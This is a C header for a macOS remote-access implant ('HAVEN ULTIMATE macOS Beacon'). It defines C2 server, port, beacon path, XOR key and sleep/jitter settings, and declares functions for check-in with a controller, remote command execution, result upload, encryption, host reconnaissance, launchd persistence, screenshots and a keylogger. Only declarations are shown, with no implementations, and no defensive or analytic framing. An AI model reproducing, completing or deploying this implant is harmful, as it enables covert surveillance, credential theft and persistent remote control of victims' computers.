/*
 * beacon.h — macOS Implant Header
 * HAVEN ULTIMATE macOS Beacon
 */

#ifndef BEACON_H
#define BEACON_H

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <pthread.h>
#include <time.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <sys/utsname.h>
#include <sys/sysctl.h>
#include <netinet/in.h>
#include <netdb.h>
#include <arpa/inet.h>
#include <fcntl.h>
#include <errno.h>
#include <dlfcn.h>
#include <curl/curl.h>
#include <openssl/ssl.h>
#include <openssl/evp.h>
#include <openssl/rand.h>
#include <jansson.h>
#include <CoreFoundation/CoreFoundation.h>
#include <ApplicationServices/ApplicationServices.h>

// ─── Configuration ────────────────────────────────────────────
#ifndef SERVER
#define SERVER "127.0.0.1"
#endif

#ifndef PORT
#define PORT 80
#endif

#ifndef PATH
#define PATH "/beacon/"
#endif

#ifndef ENCRYPTION_KEY
#define ENCRYPTION_KEY 0xAA
#endif

#ifndef SLEEP_DEFAULT
#define SLEEP_DEFAULT 60
#endif

#ifndef JITTER_DEFAULT
#define JITTER_DEFAULT 30
#endif

#ifndef MAX_TASKS
#define MAX_TASKS 10
#endif

#ifndef MAX_RESULT_SIZE
#define MAX_RESULT_SIZE 1048576  // 1MB
#endif

// ─── Function Declarations ────────────────────────────────────

// Core beacon functions
int beacon_main(void);
void beacon_cleanup(void);
int beacon_heartbeat(void);
int beacon_checkin(void);

// Communication functions
int beacon_communicate(const char* data, char** response);
int beacon_send_result(int task_id, const char* result, const char* error);

// Task handling
int beacon_process_tasks(const char* tasks_json);
int beacon_execute_command(const char* cmd, char** result);

// Encryption
void xor_encrypt(unsigned char* data, int len, unsigned char key);
char* base64_encode(const unsigned char* input, int len);
unsigned char* base64_decode(const char* input, int* out_len);
char* encrypt_aes(const char* data, int* out_len);
char* decrypt_aes(const char* data, int data_len, int* out_len);

// System info
char* get_system_info(void);
char* get_network_info(void);

// Persistence
int install_persistence(void);
int remove_persistence(void);
int launchd_persist(const char* name, const char* path);

// Post-exploitation
int screenshot(void);
int keylogger_start(void);
int keylogger_stop(void);

// Utility
char* generate_id(void);
void sleep_with_jitter(int base_sleep, int jitter_percent);
int is_root(void);
char* get_temp_path(void);
int daemonize(void);

// ─── Global Variables ─────────────────────────────────────────
extern char g_implant_id[17];
extern int g_sleep_interval;
extern int g_jitter_percent;
extern int g_running;
extern char* g_temp_path;
extern pthread_t g_keylog_thread;
extern CURL* g_curl;

#endif /* BEACON_H */
